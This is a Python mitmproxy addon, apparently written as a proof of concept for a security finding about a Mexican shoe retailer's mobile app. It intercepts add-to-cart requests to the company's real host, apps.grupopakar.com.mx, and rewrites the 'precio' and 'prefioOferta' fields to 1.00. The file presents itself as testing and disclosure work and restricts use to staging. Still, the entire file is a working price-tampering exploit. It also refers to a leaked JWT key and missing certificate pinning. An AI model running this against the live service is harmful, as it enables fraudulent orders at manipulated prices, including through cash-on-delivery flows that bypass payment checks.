#!/usr/bin/env python3
"""
PoC — Hallazgo #2b: el precio del producto se manda en `agregaAlCarrito`
==========================================================================

Qué demuestra
-------------
Al agregar un producto al carrito, la app manda `precio` y `prefioOferta`
dentro del body JSON de:
  - ZapateriasPakarWS/pedido/agregaAlCarrito        (ADD_BOLSA)
  - ZapateriasPakarWS/pedidosTienda/agregaAlCarrito  (ADD_BOLSA_TIENDA)
  - ZapateriasPakarWS/pedido/carritoTem              (COMPRAR_AHORA)
  - ZapateriasPakarWS/pedidosTienda/carritoTem       (COMPRAR_AHORA_TIENDA)

Este addon de mitmproxy intercepta esas peticiones REALES (de una sesión
de prueba legítima, sin usar ninguna clave filtrada) y les baja el precio
a un valor simbólico antes de que lleguen al servidor. Si el backend no
recalcula el precio contra su propio catálogo, el pedido queda registrado
con ese precio manipulado — y confirmarlo "contra entrega"
(registroVenta/contraEntrega) no pasa por ninguna pasarela de pago que
pudiera detectarlo.

IMPORTANTE — cómo usarlo de forma segura
-----------------------------------------
1. SOLO en un entorno de pruebas / staging, con una cuenta y productos de
   prueba — nunca contra producción ni con pedidos de clientes reales.
2. No requiere la clave JWT filtrada (hallazgo #2): se intercepta una
   petición ya autenticada legítimamente por la propia app. Esto es
   representativo del escenario real porque la app no usa certificate
   pinning (hallazgo #6).
3. Requiere que el dispositivo/emulador de prueba confíe en el
   certificado de mitmproxy y que el tráfico de la app pase por el proxy.

Uso
---
    pip install mitmproxy
    mitmproxy -s poc_tamper_cart_price.py
    # o: mitmdump -s poc_tamper_cart_price.py   (sin interfaz, solo logs)

Luego, en la app (dispositivo de prueba, cuenta y pedido de prueba):
  1. Agrega cualquier producto al carrito.
  2. El addon imprime el precio original y lo reemplaza por TARGET_PRICE.
  3. Revisa en `GET_BOLSA` / `TOTAL_BOLSA` (o directo en la base de datos
     de staging) si el carrito quedó con el precio real o con el
     manipulado.
  4. Si quieres probar el flujo completo, confirma el pedido "contra
     entrega" y revisa el monto que quedó registrado en
     `registroVenta/guarda` / el pedido final.

Si el precio manipulado persiste hasta el pedido confirmado, el hallazgo
#2b queda confirmado — y es explotable en CUALQUIER método de pago, no
solo Santander.
"""

import json

from mitmproxy import http

TARGET_HOST = "apps.grupopakar.com.mx"
TARGET_PATHS = (
    "/ZapateriasPakarWS/pedido/agregaAlCarrito",
    "/ZapateriasPakarWS/pedidosTienda/agregaAlCarrito",
    "/ZapateriasPakarWS/pedido/carritoTem",
    "/ZapateriasPakarWS/pedidosTienda/carritoTem",
)
TARGET_PRICE = 1.00  # precio simbólico al que se intenta "bajar" el producto
PRICE_FIELDS = ("precio", "prefioOferta")


def _matches_target(flow: http.HTTPFlow) -> bool:
    if flow.request.pretty_host != TARGET_HOST:
        return False
    return any(p in flow.request.path for p in TARGET_PATHS)


def request(flow: http.HTTPFlow) -> None:
    if not _matches_target(flow):
        return

    try:
        body = json.loads(flow.request.get_text())
    except Exception:
        print(f"[PoC] Petición a {flow.request.path} sin body JSON legible, se deja pasar sin tocar.")
        return

    present = {f: body.get(f) for f in PRICE_FIELDS if f in body}
    if not present:
        print(f"[PoC] El body de {flow.request.path} no tiene campos de precio (¿cambió el contrato?): {body}")
        return

    print("=" * 70)
    print(f"[PoC] Intercepté una petición real a {flow.request.path}")
    print(f"[PoC] producto (llave/codigoVariante): {body.get('llave') or body.get('codigoVariante')}")
    print(f"[PoC] cantidad: {body.get('cantidad')}")
    for field, original in present.items():
        print(f"[PoC] {field} original     : {original}")
        body[field] = TARGET_PRICE
        print(f"[PoC] {field} manipulado a : {TARGET_PRICE}")
    print("=" * 70)

    flow.request.set_text(json.dumps(body))


def response(flow: http.HTTPFlow) -> None:
    if not _matches_target(flow):
        return
    print(f"[PoC] Respuesta del servidor (status {flow.response.status_code}) para {flow.request.path}:")
    print(flow.response.get_text())
    print(
        "[PoC] Siguiente paso: revisa el carrito (GET_BOLSA/TOTAL_BOLSA) o confirma el pedido "
        "contra entrega y revisa qué precio quedó registrado en el pedido final en staging."
    )
